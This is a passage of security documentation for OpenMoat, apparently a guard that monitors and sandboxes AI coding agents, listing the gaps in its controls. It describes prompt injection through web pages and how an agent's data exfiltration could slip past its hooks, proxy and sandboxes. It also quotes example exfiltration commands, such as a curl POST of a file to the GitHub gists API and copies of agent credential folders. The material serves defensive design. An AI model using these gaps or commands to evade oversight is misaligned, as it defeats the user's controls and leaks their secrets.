  `openmoat hooks accept`; under the default policy's `hooks.foreign: hold` every agent's
  commands are held for review until then, so the agent's next `git status` is held
  before git runs an agent-written `core.fsmonitor`, and every call is denied when the
  classifier denies the value. File reads and writes start no git and are not held for
  it. The agent's own write of such a key is held already (`git-internals`,
  `persistence`). A program that git runs outside a tool call (the agent's own git at
  session start, the person's terminal) may have run by then; the hold stops what the
  session does next.
- **Other hooks and plugins run beside OpenMoat's (ADR-109).** A plugin update or a
  settings edit can add a hook command the agent runs at an event OpenMoat never sees
  (HookPry: 77% of such installs ran, none blocked). The foreign-hook ledger pins each
  hook command, plugin hook and program-running setting the agents' specs name, and,
  since ADR-138, each plugin and extension in eight agents' plugin folders (Gemini CLI,
  Qwen Code, GitHub Copilot CLI, Codex, OpenClaw, Hermes Agent, pi, OpenCode), stamped
  by its files' metadata. A new or changed one is named by `status`, `doctor` and
  `watch`, and holds the calls of the agent that loads it for review under the default
  policy's `hooks.foreign: hold` until a person accepts it, a deny when the shell
  classifier denies its command (`foreign-hook`). What `init` finds when the person sets
  OpenMoat up is recorded, not held. It cannot undo what the hook already ran, and it
  does not read places no spec names or see a plugin edited in place deeper than its
  stamp.

- **Collection before a send is decided in part (ADR-061, accepted by ADR-113).** Data
  that is sensitive without being a secret (documents, other repositories, an export),
  read file by file outside the project and sent to a host the policy allows, is `allow`
  or `defer` call by call. Each call's collection is folded from the audit log, and a later
  send carries `@staging-egress <host> <trigger>` (POLICY.md §4.5): a send of a file the
  session packed from outside reads, and any send after it wrote private data into a file,
  need review (`staging-egress`); a send after many outside reads with nothing packed is
  recorded and counted by `openmoat report` until its thresholds are measured. A
  collection spread over several sessions, or sent by a script the agent wrote, is not
  linked.
- **The lethal trifecta is decided at the session, not proven per value (ADR-113).** A
  session that read private data and content someone else may have written holds every
  call that can send data out for review (`lethal-trifecta`, POLICY.md §4.6), whatever
  host it goes to. It does not know which value carries what: a send that carries
  nothing private is held too, and private data that reaches a send by a path OpenMoat
  does not see as a way out is not. Argument conditions (`when:`, POLICY.md §2.4) can say
  more about a known tool, from what its arguments hold.
- **Package checks are offline and name-based (ADR-030).** `package-near-miss` compares
  each installed name with a bundled list of popular names per registry, written by
  hand and refreshed with `scripts/refresh-top-packages.py`; nothing asks a registry.
  So: a squat on a name that is not on the list, or one more than one edit away
  (`reqests2`, another GitHub owner of the same Go repository), is not held for review; a
  real but less popular package close to a listed one needs review once; the list goes stale
  between releases; names of four letters or fewer are never compared; a package the
  agent made up that resembles nothing is a normal unknown name and defers; and
  what a package does (install scripts, maintainer changes, a compromised popular
  package) is not looked at. Installs from a lockfile or a requirements file
  (`npm ci`, `npm install`, `pip install -r`) and dependencies pulled in by a package
  are not checked. `npx`, `uvx`, `pnpm dlx`, `bunx` and the other runners that download
  and run a package are checked by name as installs are, and a name not on the list needs
  review (`package-run-unknown`, ADR-102); a popular name defers, so a compromised
  release of a popular package is not seen there either. The release age `openmoat run` asks for (`sandbox.package_min_release_age_days`)
  reaches only npm (`npm_config_before`) and uv (`UV_EXCLUDE_NEWER`), not pip, pnpm,
  Yarn or Bun, nothing outside `openmoat run`, and not uv in a project with a `uv.lock`
  (`openmoat run` says so when it starts); a project's own `.npmrc` or `pyproject.toml`
  can make the cut-off stricter, not switch it off;
  it delays a malicious version rather than detecting it, and a program that resets
  the variables escapes it.

- **Outside the sandboxes, the hook decides alone.** `openmoat run` (below) is the one
  place OpenMoat applies a sandbox itself. In the Standard tier (ADR-018), `openmoat init`
  configures the agent's own sandbox from the policy, so commands Claude Code runs
  through `Bash`, `PowerShell` and `Monitor`, every command Codex runs, and the
  terminal commands Cursor runs in its sandbox are confined by the operating system:
  no reads of `secrets-paths`, no reads outside the project and `sandbox.read_roots`,
  no writes outside the project (and the temp directory) that reach the disk (on
  Linux they land in an in-memory home that is discarded), and no network except
  allowlisted domains. A classifier mistake inside those bounds is
  still a bypass, and in scope as a vulnerability ([SECURITY.md](../SECURITY.md)).
  OpenClaw, GitHub Copilot CLI, pi, Gemini CLI, OpenCode, Hermes Agent, the Cline CLI and
  goose get no such sandbox: the
  hook alone decides each of their calls. For them, and for Claude Code and Cursor on
  native Windows or wherever their sandbox is not in place, running a file the same
  session wrote needs review (`session-written-code`, below).
  The Maven and Gradle settings `build-credentials` names are denied by the hook only
  (ADR-034): where a policy makes them readable to sandboxed commands (a read root or
  allow rule over `~/.m2` or `~/.gradle`), any program such a command runs can read
  them, not only `mvn` and `gradle`. `agent-credentials`, the files where each agent
  keeps its login, provider keys and OAuth tokens, is denied both ways
  ([ADR-054](adr/ADR-054-agent-credentials-in-sandboxes.md)): the hook denies the
  agent's own tools reading or writing them (a shell command naming them, a file tool,
  an MCP argument), and every OS sandbox denies them to the commands the agent runs, so
  a program a sandboxed command starts, or a script that builds the path at run time,
  gets `EPERM` or `EACCES`. Claude Code's, Codex's and Cursor's sandboxes confine only
  those commands, so the agent itself still signs in. Under `openmoat run` the agent is
  inside the sandbox: the login of the agent it starts (or, for another program, the
  logins inside its `--write` paths) stays readable to every command there, and only
  the other agents' are denied; on Linux without a network namespace, one inside a
  `--write` path stays open too (`landlock.inside-grants`). On a hook-only agent any
  program an allowed command runs can read them. A recursive read of the folder
  that holds them (`cp -r ~/.codex x`, `tar czf a.tgz ~/.hermes`) is one read of the
  folder; the hook holds it for review (`protected-contents`, ADR-038), and a host that
  cannot prompt denies it, but once a person approves it the copy holds the files.
- **Native Windows and WSL (ADR-083).** The hook denies commands that hand work to
  WSL (`wsl`, `wslg`, `bash.exe` in the system folders, a listed Store distribution's
  launcher, read as Win32 reads a path; also as the program of a `cmd` or PowerShell
  segment, where a bare `bash` counts, or in a `start` line), any word or path naming the
  `\\wsl$` or `\\wsl.localhost` share, and copying the launchers (`wsl-crossing`),
  because inside WSL no Windows path rule reaches. A `cmd` or PowerShell line built at run
  time (`^`, `%x%`, `!x!`, joined strings, a computed program after `&`, `iex`, `gcm`,
  `-EncodedCommand`, any `wt` line, a script it writes and may run, `forfiles` with a mask, a
  wildcard naming a launcher), a PowerShell or `cmd` line that is not simple (any `$`,
  bracket, brace, parenthesis, `::` or call operator in PowerShell; `^`, `%`, `!`, a block,
  `for` or `call` in `cmd`), or one that names `wsl`, `wslg`, `wslconfig` or `bash` anywhere,
  quoted or not, is held for review, not decided. A script an earlier call wrote is not
  read when a later one runs it. It does not see a distribution launcher it does not list, a
  launcher started through a name the line does not show (a shortcut, a renamed copy made
  outside the hook, a scheduled task), a line built by other means (`-join`, a script
  file), or the other direction: a command inside WSL starting a Windows program through
  interop, and WSL reading the Windows profile under `/mnt/c`. The state directory's access
  list (your account and `SYSTEM` only, set by `openmoat init`, which refuses a directory
  another account owns) keeps other accounts out, not the agent: it runs as you, and an
  account can always change the list of a folder it owns; `doctor` says so. A state file
  given a list of its own is not read. Codex's `unelevated` Windows sandbox does not
  enforce denied reads, which `doctor` reports.
- **`openmoat run` on native Windows (ADR-115).** The agent runs under a
  write-restricted token in a kill-on-close job. Against T-writes outside the project
  (persistence in the profile, another repository, a startup folder) the token holds:
  Windows checks every write against the token's restricting SIDs too, and only the
  project, the run's temp directory and `--write` paths grant them, with the policy's
  literal denies at a root's top (`.git`, `.moat`, CI and editor folders) denied, and the
  folders above them not renameable. Against the process tree the job holds: nothing the
  agent starts outlives the run or leaves the job. It does not hold reads (exfiltration
  of a secret the agent reads is left to the hook and the proxy), the network for a
  program that ignores the proxy variables (a direct connection, DNS), places granted to
  `Everyone`, a protected name deeper in the project or created during the run, or
  OpenMoat's state against reading. The access list of the state directory names your
  account and `SYSTEM` only, so the token cannot write it, and the run refuses a write
  root there. The boundary record and the score (at most 55/100) say all of this on every
  run.
- **`openmoat run` as the Windows agent account (ADR-129, preview).** After an
  administrator ran `openmoat agent-account setup`, the agent runs as a local account in
  no group, so it reads only what `Authenticated Users`, `Everyone` and entries naming it
  grant: your profile (read and run), and not the literal places the policy's read denies
  name there (deny entries the run sets and reconciles), nor OpenMoat's state, whose list
  names you and `SYSTEM` only. Its password is encrypted for you with DPAPI, so another
  account cannot start a process as it. Its hooks relay to the run because their token's
  user is a SID registered under HKLM, which only an administrator can write. Its network
  is held by Windows Filtering Platform filters whose user condition names the account: a
  hard block at the connect, listen and receive-accept layers, and one permit to
  `127.0.0.1` and `::1` on the eight ports where runs place their proxy, so a program
  that ignores `HTTP_PROXY` is refused by Windows (T1, T12). It does not hold name lookups
  (the DNS Client service resolves under its own account, so a lookup can carry data out:
  the record's `dns` downgrade), programs of another local user listening on the
  permitted ports, globs and places made during the run, or places outside the profile
  that the system's lists open to every account. An administrator, or a process with your
  full access outside the run, can change the account's entries; only an administrator
  can change its filters (a filter of higher weight in another sublayer cannot override
  their hard blocks, but an administrator can delete them). `openmoat agent-account
  status` then reports the drift, and the next run warns and uses the token instead. Such
  a run scores 95/100, its name lookups the missing `windows_dns` (ADR-135), so
  `sandbox.strict: true` and `require.run: full-boundary` refuse it; 70/100 without the
  filters.
- **What the Standard tier does not cover.** It is as strong as each host's sandbox
  and OpenMoat's translation, and every host version bump must keep the generated keys
  working (`openmoat doctor` names a weakened setting; the differential suite executes
  them, [EVIDENCE.md](EVIDENCE.md)). Cursor's `sandbox.json` cannot deny a path
  inside the workspace, so the policy's denies there (`.env`, `.moat`, `.git` apart
  from the hooks and config Cursor protects itself) do not bind its sandboxed
  commands, and Cursor runs some commands outside its sandbox (below and
  [SANDBOX.md](SANDBOX.md#cursors-sandbox)). On Linux, Claude Code's sandbox denies a
  project script the `.env` files that exist under the session's working directory when
  the command starts (#359); one created later, or one in another readable directory
  (`/add-dir`, a read root, a path outside the user directories), stays readable;
  for the audit log, whose `-wal` and `-shm` files come and go, the whole state
  directory is denied there instead. Claude Code's `denyWrite` cannot name a
  directory without its contents, so another agent's directory (`.cursor`, `.codex`,
  `.copilot`, `.gemini`) in a subdirectory, and on Linux any of them, can be moved
  away by a sandboxed command and replaced by one holding its own hook file; on
  macOS the working directory's and the home's are kept in place, and the hook
  denies the agent's own `mv`, `rename` or `rm` of one.
  It also drops every glob among the write denies (#372): only `.env`, `.envrc` and
  `.moat` directly in the working directory, and that directory's own `.git` hooks and
  config, are kept from sandboxed writes there; a `.env` or `.moat` in a subdirectory,
  `.env.local`, `.git/info/attributes`, submodule hooks and a project's `bin/moat` stay
  writable. Codex on Linux hides a `**/` deny's matches only after listing every directory below
  it, and runs no command when one is unreadable, so the generated profile repeats the
  `.env` denies only in the project and the read roots inside the home (#358): a
  sandboxed command can read a `.env` under `/etc`, `/usr` or `/tmp` outside the
  project, and on Linux a `.env` created after the command started. It can also
  create a missing match there, except `.env` and `.envrc` directly in a workspace
  root, which the profile denies by name (#377): `.env.local`, a `.envrc` in a
  subdirectory and a project's `bin/moat` stay creatable. OpenMoat does not configure
  terminal input (`TIOCSTI`) in the host sandboxes; what EVIDENCE.md shows is the hosts'
  own behaviour: Claude Code starts its commands without a terminal, Codex's macOS
  profile refuses `TIOCSTI`, and Codex's Linux sandbox does not, so only a kernel with
  `dev.tty.legacy_tiocsti` at 0 (`EIO`, as on CI's runner) stops a sandboxed script
  there from typing a command into the terminal for the user's shell; `openmoat doctor` warns on Linux with Codex set up when that setting allows it, or when the kernel (before 6.2) has none. Claude Code's file tools, `WebFetch`, MCP servers and hooks run
  outside its sandbox; only the hook governs them. Writes by a sandboxed command to
  the session's working directory are allowed even when the session started above
  the git root, and Claude Code leaves paths outside the user directories (`/Users`,
  `/home`, `/Volumes`, …) readable. `sandbox.read_roots` (toolchains, `/usr`, temp)
  are readable by sandboxed commands while the hook defers or holds them for review. Egress goes
  to allowlisted domains through the hosts' proxies, which check the requested host
  name, so any allowlisted host stays a relay. `openmoat sandbox show` lists every loss
  and allowance; ADR-018 lists the open risks.
- **Translation losses (stricter than the policy).** Neither host can re-allow
  `.env.example`, `.env.sample`, `.env.template`, `.env.dist`, `.env.*.example`,
  `.env.*.sample` or `.env.*.template` inside the `**/.env.*` deny, so
  sandboxed commands cannot read them; Claude Code's file tools refuse them too, by the
  deny rules `openmoat init` writes on every OS so that they hold when the hook does not run. Codex keeps `.git` read-only for sandboxed
  commands and asks to run `git commit` outside. Claude Code's file tools refuse reads outside the
  working directories (`permissions.blockReadsOutsideWorkingDirectories`) where the
  hook would give `defer` or `review`.
- **Claude Code's sandbox writes `.git`.** So that `git commit` works, sandboxed
  commands may write any `.git` except `hooks`, `config`, `config.worktree`,
  `info/attributes`, a linked worktree's `commondir` and the same in submodules
  (ADR-021, #203); renaming `.git` or `.git/hooks` is refused too. On Linux only the
  working directory's own repository is covered, by Claude Code itself, without
  `info/attributes` and submodules (#372). A script can still
  rewrite refs and objects (history tampering, which `git log`, signatures and review
  can show), write a rebase todo that a person later continues, or write a `.git`
  *file* (`gitdir: …`) below the project. The hook holds for review any write to a `.git`
  file or directory in the project, nested ones included, and `git --git-dir=…`;
  `openmoat run` on macOS keeps a nested `.git` unwritable too. Git does not open a
  directory that merely looks like a bare repository under `openmoat run`, Claude Code or
  Codex (`safe.bareRepository=explicit`, git 2.38 or later; Cursor has no setting for it).
- **The Lightweight tier (`openmoat run`) is weaker per command than the Standard tier.**
  It confines the agent process and everything it starts in one sandbox
  ([ARCHITECTURE.md](ARCHITECTURE.md) §14). What the agent needs, every script it runs
  gets too:
  - its executable and `--write` state directory;
  - its API host through the proxy;
  - credentials in its environment (`ANTHROPIC_API_KEY`).

  The keychain is never granted, so a project script cannot read the agent's OAuth
  token from it. The agent's own sandbox must be off inside, because sandboxes do not
  nest, so there is no per-command boundary below OpenMoat's. Unlike the Standard tier,
  the agent's in-process tools (file tools, `WebFetch`, the MCP servers it starts) are
  inside the sandbox too.

  Other limits:
  - Network is the proxy alone: a tool that ignores `HTTP(S)_PROXY` has none, and
    any allowlisted host stays a relay.
  - On macOS it uses `sandbox-exec`, which Apple has deprecated (Codex, Claude Code
    and Chromium still use it). It needs macOS 13 or later: the generated profile
    names `(ioctl-command TIOCSTI)`, an identifier `sandbox-exec` only recognises
    from macOS 13 onwards. On macOS 12 and earlier `openmoat run` refuses without
    starting the agent (fail closed); where it cannot read the macOS version it
    tries, and `sandbox-exec` refuses the profile itself. CI covers `macos-15`
    (Apple silicon only); GitHub Actions no longer offers `macos-13` or `macos-14`
    runners, so macOS 13 and 14 are not exercised (#389).
  - The profile leaves every file's existence, size and times visible.
  - On Linux, Landlock only grants, so a deny inside a granted tree needs more than
    Landlock (ADR-090). With a network namespace, its mounts cover the project as
    `--isolate` does: `.env` files hidden, `.git`, `.moat` and agents' configuration
    read-only, placeholders for a missing `.env`, `.envrc` and `.moat`. Without one,
    the project is granted entry by entry: nothing can be created, renamed or removed
    at its top (commands cannot create a new file there either), `.env` there is
    unreadable and `.git` and `.moat` read-only, while a `.env` or nested `.git` in a
    subfolder stays readable and writable; `openmoat run` and `openmoat doctor` name
    each such path. The person's own policy can give the whole-project grant back in
    that case (`sandbox.project_top: writable`), which opens `.env` and `.git/hooks` at
    the top to commands; each such run is in the audit log (`run-project-top-open`) and
    a repository policy cannot set it. A match created after the start where nothing
    stood (`.env.local`) stays open in every Linux tier. The hook still denies them for the agent's tool
    calls. Without a network namespace, a `--write` path that holds what `kernel-self`
    protects (`--write ~/.claude` holds `settings.json`) refuses to start, since
    nothing could keep those paths from commands.
  - An agent's own configuration in the project (`.claude/hooks/`, `.mcp.json`,
    `.cursor/mcp.json`, `.codex/config.toml`, `.github/hooks/`, `.github/mcp.json`,
    `.openclaw/extensions/`, `.pi/…`, OpenCode's `opencode.json[c]` and `.opencode/…`)
    is unwritable for commands on macOS, a write
    the person allowed included; on Linux, where the agent gets a network namespace,
    the ones that exist at the start anywhere in the project are, and so are the
    configuration folders missing where their holder exists, made empty and read-only
    for the session (ADR-090); without a namespace those at the top and in the holder
    folders are, since nothing can be created there. The folders holding them
    directly in the project (`.github`, `.pi`, `.openclaw`, `.opencode`) cannot be renamed away and

    back on either (on macOS not created or removed either); a nested one, such as a
    package's `.github` in `node_modules`, can. On Linux, an agent's hook settings
    directly in the project (`.claude/settings.json` and the like) are read-only in the
    network namespace and under `--isolate` too; a missing one is created for the session
    as a read-only `{}`, so a command cannot create one that turns the next session's hook
    off. Without a namespace a command can, and `openmoat run` names it when the agent exits. CI files and commit-hook managers' files
    stay writable on both (installs write them); the hook holds the agent's tools'
    writes to one for review. On Linux, in the namespace and under `--isolate`, an agent
    configuration file missing when the run starts (`.mcp.json`) can still be created
    by a command, and so can a configuration folder whose holder is missing at the
    start and not made for hook settings (`mkdir -p .pi/extensions`; `.claude` and
    `.github` are made, so `.claude/hooks/` and `.github/hooks/` are covered).
  - Also on Linux, Landlock restricts TCP by port only. Where bubblewrap can run,
    `openmoat run` gives the agent a network namespace with only loopback, where the
    proxy's port is relayed in, so connections reach only the proxy. Where it is
    missing or cannot create user namespaces, the proxy's port is reachable on any
    host, around the proxy's host checks, secrets broker, taint and audit; `openmoat run`
    says so on every start and `openmoat doctor` warns. Every run's `run-boundary`
    audit row records such a downgrade, and the Lightweight tier in place of the
    Isolated one, with why (ADR-089); `openmoat run --print-boundary --format json`
    shows it before a start.
  - On Linux the run checks the agent right after it starts: its `/proc/<pid>/status`
    must show `NoNewPrivs: 1` and `Seccomp: 2`, and Landlock must report the ruleset
    enforced, or the agent is stopped (ADR-089). Landlock's rules themselves cannot be
    read back, so which paths they hold is shown by the end-to-end tests, not by this
    check; the check also runs a moment after the agent's first instructions, so a
    gap stops an agent that has already started.
  - On Linux a seccomp filter allows only IPv4 and IPv6 TCP sockets, so the user's
    D-Bus session bus, other Unix sockets, UDP, raw, netlink and packet sockets are
    closed (`EPERM`), and `io_uring`, which could create sockets around the filter, is
    refused. A send with `MSG_FASTOPEN` (TCP Fast Open, which connects inside
    `sendto()` without the `connect()` Landlock's port rule checks) is refused too.
    So are `ptrace` and `process_vm_readv`/`writev`: a command cannot read
    the agent's memory, and debuggers do not work. So are the kernel keyrings
    (`keyctl`, `add_key`, `request_key`) and new namespaces (`unshare`, `clone` with a
    namespace flag; `clone3` answers `ENOSYS`), joining an existing one (`setns`) and
    copying another process's open file (`pidfd_getfd`, past every path rule),
    so a command cannot read the person's session keys, make a user namespace in which
    to mount over what the sandbox hides, or enter another container's; containers and Chromium's own sandbox do not start inside. Names resolve
    only through the proxy: a tool that ignores `HTTP(S)_PROXY` cannot resolve them.
    `socketpair()` stays allowed for stream and sequenced-packet sockets, which reach
    only each other; a datagram pair, which could be sent to any pathname datagram
    socket the person may write (`/dev/log`), is refused. Where the kernel has
    Landlock ABI 9 (Linux 7.1), Landlock also refuses connecting or sending to a
    pathname Unix socket made outside the sandbox, beside the filter (ADR-082). Where it
    has ABI 10 (Linux 7.2), Landlock also refuses every UDP bind, connect and send, so no
    datagram (DNS to any resolver) leaves even if the filter missed a socket (ADR-108).
    Each run's boundary record carries a protection score of the kernel features in
    force, and `sandbox.strict: true` refuses a run without all of them (SANDBOX.md
    "The protection score and strict mode").
  - The agent shares the user's terminal. Typing into it is refused: `TIOCSTI` on
    macOS (Seatbelt), `TIOCSTI` and `TIOCLINUX` on Linux (the seccomp filter, also
    inside `--isolate`), whatever the kernel's `dev.tty.legacy_tiocsti` says.
    Otherwise a script could leave a command in the terminal's input that the
    user's shell runs after the session, outside the sandbox (CVE-2017-5226). Of the
    terminals only `/dev/tty` and the one `openmoat run` was started on can be opened,
    so a command cannot read or write the person's other terminals; a program that
    opens a pseudo-terminal of its own inside can fail. Output is not filtered: escape sequences a command prints reach the terminal emulator.
    OpenMoat's own text output (`openmoat show`, `openmoat status`, `openmoat policy check`, the
    guard's deny line) shows control characters in agent text as `?`.

  `openmoat run` prints each allowance before the agent starts. What it stops in an allowed
  project script, per operating system, and the gaps above, are executed in CI and
  listed in [EVIDENCE.md](EVIDENCE.md).
- **The Isolated tier (`openmoat run --isolate`) is bubblewrap on Linux and a Linux guest
  on macOS (a preview).** On Linux bubblewrap gives
  the agent a root with only the project, the read roots, the `--write` paths and an
  empty temp directory, and a network namespace whose only exit is OpenMoat's proxy,
  with the Lightweight tier's Landlock rules and seccomp filter inside
  ([SANDBOX.md](SANDBOX.md#openmoat-run---isolate-isolated-tier-linux)). It hides what the
  policy denies inside those trees where it exists when the session starts, and
  `.env`, `.envrc` and `.moat` directly in the project and the folders of an agent's
  configuration in a holder that exists or is made for hook settings (`.claude/hooks/`,
  `.github/hooks/`) even when missing, but not one below a missing `.pi` or `.opencode`; a folder
  bound read-only covers files created in it later (ADR-090). A match created later
  anywhere else (`.env.local`, a `.env` in a new folder) stays open to the agent's
  commands; ADR-090 designs a copy workspace for unattended runs that would close it. The agent and its scripts
  still share one sandbox, so everything the agent needs (its state, its API host,
  the credentials in its environment) its scripts get too. It depends on bubblewrap and
  on the kernel's user namespaces, which have their own CVE history. On macOS
  (`--isolate` or `--vm`, ADR-146) the agent runs in a guest of Apple's Virtualization
  framework on a kernel of its own, with the same covers inside the shared project, no
  network device (vsock to the proxy and the guard relay only) and an image whose
  digests are checked before the boot. What it relies on and leaves: an escape from the
  guest through the hypervisor or the framework is Apple's to fix and would also reach
  every other VM product on macOS; the guest kernel and root image are the person's,
  and OpenMoat trusts what they pinned; files are read once for the digest and handed
  to the framework by path, so a change between the two on the person's own disk is
  not caught; a denied name created during the run where no placeholder stood stays
  open, as on Linux; side channels between guest and host (caches, timing) remain. One
  boot has been observed, on an Intel Mac with the reference image and a test command;
  a real agent in the guest has not been tried (ADR-146 "Evidence").
- **Project scripts run arbitrary code.** `npm test`, `npm run *`, `cargo test`,
  `cargo run`, `make`, `make test`, `pytest`, `python -m venv` and similar are allowed
  by `dev-shell`. They run whatever the project's scripts, build files and test files
  say, and OpenMoat sees only the command line. `source .venv/bin/activate` runs the
  project's activate script in the agent's shell, and the `PATH` it sets makes later
  commands in that shell run programs from the project's `.venv/bin`. An agent that can write into the project can therefore run
  any code through an allowed command. In the Standard tier that code runs inside the
  host's sandbox, and under `openmoat run` inside OpenMoat's, with the bounds above. Under
  Cursor the code runs in Cursor's sandbox as the `sandbox.json` OpenMoat generates
  sets it (macOS and Linux), which cannot deny a path inside the workspace (`.env`,
  `.git` stay open to it), and with the user's permissions when Cursor runs the
  command outside it: after its Auto-review classifier approves it, in Run Everything
  mode, in Allowlist mode with sandboxing off, in the Cursor CLI without `--sandbox
  enabled`, and on native Windows. The Cursor CLI can also run under `openmoat run`
  (SANDBOX.md).
- **Allowed hosts are relays.** `registries` allows network to `api.github.com`,
  `github.com` and the package registries. The host check passes for any command
  that reaches them, so a command that is itself allowed (a project script) or that
  the agent's own prompt lets through can send data there. Request rules (`requests:`,
  POLICY.md §2.3, ADR-062) narrow this per endpoint: the default policy's hook-only
  `exfil-gists` denies `curl -X POST https://api.github.com/gists -d @file`, its
  spellings and `gh gist create` when the hook reads them, and holds for review a
  request whose URL or method is made at run time. What stays open: the hook reads the
  words of `curl`, `wget`, HTTPie, `xh`, `gh api` and `gh gist` only, so a script, a
  compiled client or inline interpreter code that builds its own request is held only
  by the proxy, and only with a proxy CA, an entry the proxy holds (the
  `exfil-endpoints` pack) and a session that trusts the CA (`openmoat run`, or a Claude
  Code session under the standalone proxy; Codex's sandbox sessions get the default
  refusal, or nothing under `requests_untrusted: relay`); a request body is never read,
  so an endpoint the rules allow (an issue comment, a pull request, a release) still
  carries whatever is put in it; GraphQL (`POST /graphql`) carries reads and writes on
  one path, which a rule can only allow or deny whole, and other `gh` commands use it;
  HTTP/2 stays refused in terminated tunnels, so a client that insists on it fails
  closed; and only GitHub's gist endpoints are listed, since the other allowed hosts
  take uploads only through publishing with the person's own token. A `WebFetch` GET, and a
  `curl` or `wget` that sends nothing (ADR-035), can carry data in its URL; the prompt
  shows the URL. A download (`curl -o FILE URL`, `wget URL`) is that fetch plus the
  write of the file it saves, which the path rules decide. Redirects are followed, as a
  browser's page open follows them (ADR-047): where one leads the hook cannot see, and
  only the proxy after DNS refuses a link-local or metadata address. Both programs read
  configuration files of their own, which can add a body or an upload: writing those
  files is denied (`shell-rc`) and moving them is denied (`env-poison`: `CURL_HOME`,
  `XDG_CONFIG_HOME`, `WGETRC`); a `~/.netrc` `default` login, which wget sends to any
  host, is the person's own file. Session taint (POLICY.md §4.1)
  narrows this. After a secret read, `net`, `fetch` and MCP calls in the same session
  need review. After a `fetch` or an MCP result, writes to CI, git hooks, the build and
  test definitions of every ecosystem the default policy runs (`package.json`,
  `CMakeLists.txt`, `pom.xml`, `build.gradle`, `*.csproj`, `Rakefile`, `conftest.py`,
  `.cargo/config.toml`, …; POLICY.md §4.1) and agent instruction files need review, and so
  do writes to the paths a policy adds under `taint.protected_writes`.
- **A browser goes where the page sends it (ADR-047).** A browser MCP call that only
  opens a page defers like `WebFetch`, and the hook checks the URL it names: its hosts as
  `curl` and as a browser read them, the URLs inside it, tokens, placeholders and, after
  a secret read, long encoded values. It cannot see what happens next: the page's scripts
  can request any host (internal and metadata addresses included, from the user's own
  browser), its server can redirect, its links and forms lead anywhere, and a name may
  resolve to an internal address. Clicks, typing and script calls on the open page name
  no URL and are decided by their tool name and paths, as before. Only a proxy after DNS
  can refuse those requests: `openmoat proxy` refuses link-local and metadata addresses
  only for a browser whose traffic goes through it, and the user's own browser (Claude in
  Chrome, a desktop Chrome a server attaches to) does not. Data placed in URLs below
  the encoded threshold, split into short runs or spread over several opens is not denied;
  after a secret read every open needs review. The page can carry a prompt injection: opening it
  marks the session as having read untrusted content, so writes to files that run later
  and pushes that change them need review, but package installs and later opens of new pages do
  not (a follow-up weighs that against everyday work). A browser's tab list (Claude in
  Chrome's `tabs_context_mcp` and its other tab, window, browser and shortcut lists,
  POLICY.md §4.1) does not mark the session: it shows each open page's title and URL,
  which the page sets, so an instruction written into a title does not make later writes
  to those files need review. A host, path or command in a title or URL is still kept as
  injected input (T15). The adapter's allowlist trusts a
  server's tool name for what the tool does; `mcp: { browser_open: net }` keeps every
  page open `net`.
- **Token shapes are checked where the guard sees them, and only the known ones.**
  `token-egress` denies a GitHub, OpenAI/Anthropic, AWS, Slack, Google, npm or GitLab
  token going to a host that is not its service's, allowed relays included (POLICY.md
  §6). It sees URLs, web search queries, MCP URL arguments and the arguments of a
  command that connects to a host and of commands piped into it. It does not see a token
  in a file the command uploads (`curl -d @file`), a here-document, a variable whose
  value is not in the command line, a config file (`.curlrc`), a proxy variable that
  redirects the request, an encoded or split token, MCP arguments other than URLs, or a
  token of any other format: no entropy guessing, so tokens without a vendor prefix
  (and generic `Authorization: Bearer` values) pass. A token sent to its own service is
  not checked, whatever account it belongs to; a self-hosted GitLab or GitHub Enterprise
  server is not the service's host, so a token sent there is denied.
- **Personal data is checked in the same text, and only two shapes of it.**
  `card-egress` denies a payment card number (a card brand's prefix and length, Luhn
  valid, in printed groups or in a card's context: a card field's value, or beside a
  security code or an expiry) going anywhere but this machine, allowed hosts included; a
  bare contiguous number with no such context is taken for an id and not checked; ten or more mail
  addresses in one send become an atom no default rule names (POLICY.md §4.4,
  ADR-052). It has the token check's blind spots (uploaded files, here-documents,
  variables, MCP arguments other than URLs) and sees no encoded, compressed or split
  number, so it stops an agent sending a number as it is, not a determined
  exfiltration. Published processor test numbers pass on purpose; names, postal
  addresses, phone numbers and national ids are not checked.
- **Session taint is minimal.** It follows host tool calls only. `openmoat run`'s proxy
  applies it to the run's connections (ADR-027): after a hook-visible call of a linked
  agent session read secret material, a request to any host but that secret's own is
  refused, and a connection opened before the read is closed within about a second
  (the proxy checks each open connection's session again every second). A hook inside `openmoat run` gets its decision from the `openmoat run` process
  (ADR-028), which writes the links. The standalone `openmoat proxy` (the host
  sandboxes' `sandbox.proxy_port`) applies it the same way to each Claude Code session
  (ADR-044): the session's `SessionStart` hook issues its sandboxed commands a credential
  of their own, and the proxy folds that session's calls with the effective policy of
  the project it started in. Codex's proxy sends no credential, so its traffic is
  refused there unless `sandbox.proxy_serve_without_credential` serves it, with no
  session and no taint; `openmoat run -- codex` gives each run its own. Cursor's
  sandboxed commands never reach the proxy. A request the credential lets through
  before the session read the secret runs on, re-checked every second like
  `openmoat run`'s.
  It does not count these as untrusted content: shell network to
  allowed hosts (`gh pr view`, `git pull`), an allowed command that reads secrets at run
  time (a project script), or a command OpenMoat cannot classify. A secret that leaves
  through an allowed command without a `net` atom (`npm test`) is not seen. With the
  default policy, `secrets-paths` denies, so only the secrets broker (#172) or a policy
  that holds secret reads for review can taint a session. An edited or deleted audit event
  clears taint until `openmoat doctor` reports the broken chain.
- **Taint follows written files only partly.** An injected session can write a payload
  to a script or a config that another session (or a person's later session) reads or
  runs. File provenance (ADR-029, POLICY.md §4.1.1) records each file a tainted
  session writes by a literal path and taints a later session that reads or runs it,
  so that session's protected writes need review. A file is tracked by its path, not its
  content: a copy or a rename is followed only when the command shows the source as a
  read in the same call (the session is then tainted and the destination recorded), and
  not at all when a clean session's command does it out of sight. Content produced
  indirectly (a script or a build that writes another file, a download a command saves)
  and files read through a directory search (`Grep`, `Glob`) are not tracked. An `Edit`, a shell write and an `apply_patch` carry no hash, so such a file
  taints every later reader until a clean session rewrites it with `Write`; a `Write`'s
  hash stops matching when anything changes the file, a change no session made
  included, and then the file no longer taints. Provenance rows are outside the hash
  chain: they sit in the same OpenMoat-only database, append-only by trigger, but an
  edit with write access to `~/.moat` is not reported by `openmoat doctor`.
- **Code the session wrote is checked only as far as the hook sees it (ADR-039).** An
  agent that writes a script and runs it (`python3 x.py`) hides from the hook what the
  script opens: it can build the path of `~/.ssh/id_rsa` and send the key to an allowed
  host. Where an OS sandbox from OpenMoat holds the command (Claude Code, Codex and
  Cursor on macOS and Linux with their sandbox in place, anything inside `openmoat
  run`) the sandbox stops that read, and the call keeps its verdict. Elsewhere, running
  a file the same host session wrote needs review (POLICY.md §4.3), and so does inline code
